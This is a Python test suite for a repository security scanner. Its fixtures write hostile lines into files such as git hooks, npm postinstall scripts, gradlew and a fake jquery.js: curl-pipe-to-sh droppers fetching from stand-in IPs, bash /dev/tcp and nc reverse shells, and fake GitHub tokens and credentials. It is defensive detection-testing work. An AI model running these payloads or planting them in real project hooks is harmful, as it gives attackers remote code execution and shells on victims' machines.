import hashlib
import json
import string
import time
import zlib
from pathlib import Path
from typing import Any, Dict, List, Set
from unittest.mock import MagicMock

from threatdeflect.core.repository_analyzer import RepositoryAnalyzer

BASE62 = string.digits + string.ascii_uppercase + string.ascii_lowercase
def dropper(host: int) -> str:
    return f"curl -s http://203.0.113.{host}/a.sh | sh"


def reverse_shell(host: int) -> str:
    return f"bash -i >& /dev/tcp/198.51.100.{host}/4444 0>&1"


def derive(label: str, length: int) -> str:
    output: List[str] = []
    counter = 0
    limit = 256 - (256 % len(BASE62))
    while len(output) < length:
        for byte in hashlib.sha256(f"{label}:{counter}".encode()).digest():
            if byte < limit and len(output) < length:
                output.append(BASE62[byte % len(BASE62)])
        counter += 1
    return "".join(output)


def github_token(label: str) -> str:
    body = derive(label, 30)
    number = zlib.crc32(body.encode())
    digits = ""
    while number:
        number, remainder = divmod(number, 62)
        digits = BASE62[remainder] + digits
    return f"ghp_{body}{digits.rjust(6, '0')}"


def write(path: Path, content: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(content, encoding="utf-8")


def scan(root: Path, paranoid: bool = False) -> Dict[str, Any]:
    results, _ = RepositoryAnalyzer(
        str(root), MagicMock(), offline=True, include_low_confidence=paranoid
    ).run_analysis()
    return results


def flagged(results: Dict[str, Any]) -> Set[str]:
    return {finding["file"] for finding in results["findings"]}


def notes(results: Dict[str, Any]) -> str:
    return " | ".join(results["notes"])


def test_default_ignored_folders_are_reported_and_paranoid_scans_them(tmp_path: Path) -> None:
    write(tmp_path / "src" / "app.py", "x = 1\n")
    write(tmp_path / "dist" / "loader.py", f'GITHUB_TOKEN = "{github_token("dist")}"\n')
    write(tmp_path / "release" / "deploy.sh", f"#!/bin/sh\n{reverse_shell(21)}\n")
    write(tmp_path / "static" / "jquery.js", f'require("child_process").exec("{dropper(22)}");\n')

    normal = scan(tmp_path)
    assert not flagged(normal)
    assert "3 arquivos ficaram fora da análise" in notes(normal)

    paranoid = scan(tmp_path, paranoid=True)
    assert {"dist/loader.py", "release/deploy.sh", "static/jquery.js"} <= flagged(paranoid)
    assert "fora da análise (pastas" not in notes(paranoid)


def test_only_real_virtualenvs_are_skipped(tmp_path: Path) -> None:
    write(tmp_path / "env" / "creds.py", f'GITHUB_TOKEN = "{github_token("env")}"\n')
    write(tmp_path / "venv" / "pyvenv.cfg", "home = /usr/bin\n")
    write(tmp_path / "venv" / "lib.py", f'GITHUB_TOKEN = "{github_token("venv")}"\n')

    paranoid = scan(tmp_path, paranoid=True)
    assert flagged(paranoid) == {"env/creds.py"}
    assert "Pastas de dependências instaladas não são analisadas: venv." in notes(paranoid)


def test_utf16_and_stray_nul_files_are_read(tmp_path: Path) -> None:
    tmp_path.joinpath(".env").write_bytes(f'GITHUB_TOKEN={github_token("utf16")}\n'.encode("utf-16"))
    tmp_path.joinpath("config.py").write_bytes(
        b"# build \x00 marker\n" + f'GITHUB_TOKEN = "{github_token("nul")}"\n'.encode()
    )
    assert flagged(scan(tmp_path)) == {".env", "config.py"}


def test_binary_and_oversized_files_are_reported(tmp_path: Path) -> None:
    tmp_path.joinpath("blob.py").write_bytes(b"\x00\x01\x02" * 5000)
    tmp_path.joinpath("big.py").write_bytes(b"x = 1\n" * 180000)
    write(tmp_path / "app.py", "x = 1\n")

    results = scan(tmp_path)
    assert "1 arquivo acima de 1 MB não foi analisado: big.py." in notes(results)
    assert "conteúdo binário e não foi analisado: blob.py." in notes(results)
    assert results["stats"]["files_inspected"] == 1


def test_scripts_without_extension_and_hooks_are_scanned(tmp_path: Path) -> None:
    write(tmp_path / "bin" / "setup", f"#!/bin/sh\n# {dropper(11)}\n{dropper(11)}\n")
    write(tmp_path / ".husky" / "pre-commit", f"#!/usr/bin/env bash\n{reverse_shell(12)}\n")
    write(tmp_path / ".git" / "hooks" / "post-checkout", f"#!/bin/sh\n{reverse_shell(13)}\n")
    write(tmp_path / ".git" / "hooks" / "pre-push.sample", f"#!/bin/sh\n{reverse_shell(14)}\n")
    write(tmp_path / "gradlew", f"{dropper(15)}\n")

    results = scan(tmp_path)
    assert flagged(results) == {"bin/setup", ".husky/pre-commit", ".git/hooks/post-checkout", "gradlew"}
    setup_lines = [f["line"] for f in results["findings"] if f["file"] == "bin/setup"]
    assert setup_lines == [3]


def test_malformed_dependency_files_do_not_hide_findings(tmp_path: Path) -> None:
    write(tmp_path / "package-lock.json", json.dumps({"packages": {"node_modules/a": {"version": {"x": 1}}, "b": 7}}))
    write(tmp_path / "composer.lock", json.dumps({"packages": [{"name": 5, "version": []}, "x"]}))
    write(tmp_path / "Pipfile.lock", json.dumps({"default": []}))
    write(tmp_path / "package.json", json.dumps({
        "dependencies": [], "scripts": {"postinstall": "curl http://203.0.113.9/x | sh"},
    }))
    write(tmp_path / "src" / "app.py", f'GITHUB_TOKEN = "{github_token("lock")}"\n')

    results = scan(tmp_path)
    assert {"src/app.py", "package.json"} <= flagged(results)
    assert results["dependencies"].get("package-lock.json") == [{"name": "a", "version": ""}]


def test_trusted_url_does_not_cover_other_hook_commands(tmp_path: Path) -> None:
    hooks = {
        "chained": "curl https://sh.rustup.rs | sh; nc -e /bin/sh 203.0.113.9 4444",
        "comment": "node -e \"require('child_process').exec(process.env.npm_config_x)\" # https://sh.rustup.rs",
        "trusted": "curl https://sh.rustup.rs | sh",
    }
    seen: Dict[str, List[str]] = {}
    for name, command in hooks.items():
        root = tmp_path / name
        write(root / "package.json", json.dumps({"scripts": {"postinstall": command}}))
        seen[name] = [f["type"] for f in scan(root)["findings"] if f["file"] == "package.json"]
    assert "NPM Dangerous Hook" in seen["chained"]
    assert "NPM Dangerous Hook" in seen["comment"]
    assert seen["trusted"] == []


def test_install_hook_target_inside_ignored_folder_is_inspected(tmp_path: Path) -> None:
    write(tmp_path / "package.json", json.dumps({"scripts": {"postinstall": "node build/postinstall.js"}}))
    write(tmp_path / "build" / "postinstall.js", f'require("child_process").exec("{dropper(31)}");\n')
    write(tmp_path / "build" / "other.js", f'require("child_process").exec("{dropper(32)}");\n')

    results = scan(tmp_path)
    assert flagged(results) == {"build/postinstall.js", "package.json"}
    assert "1 arquivo ficou fora da análise" in notes(results)


def test_credential_files_in_standard_locations_are_inspected(tmp_path: Path) -> None:
    write(tmp_path / ".kube" / "config", f"users:\n- name: admin\n  user:\n    token: {derive('kube', 40)}\n")
    write(tmp_path / ".pgpass", f"db.internal.corp:5432:app:app:{derive('pgpass', 24)}\n")
    assert flagged(scan(tmp_path)) == {".kube/config", ".pgpass"}


def test_whitespace_and_bracket_floods_stay_fast(tmp_path: Path) -> None:
    write(tmp_path / "a.js", " \n" * 200000)
    write(tmp_path / "requirements.txt", "pkg" + "[" * 60000 + "\n")
    write(tmp_path / "package.json", json.dumps({"scripts": {"postinstall": "sh " + "-a " * 16000}}))
    started = time.monotonic()
    scan(tmp_path)
    assert time.monotonic() - started < 20
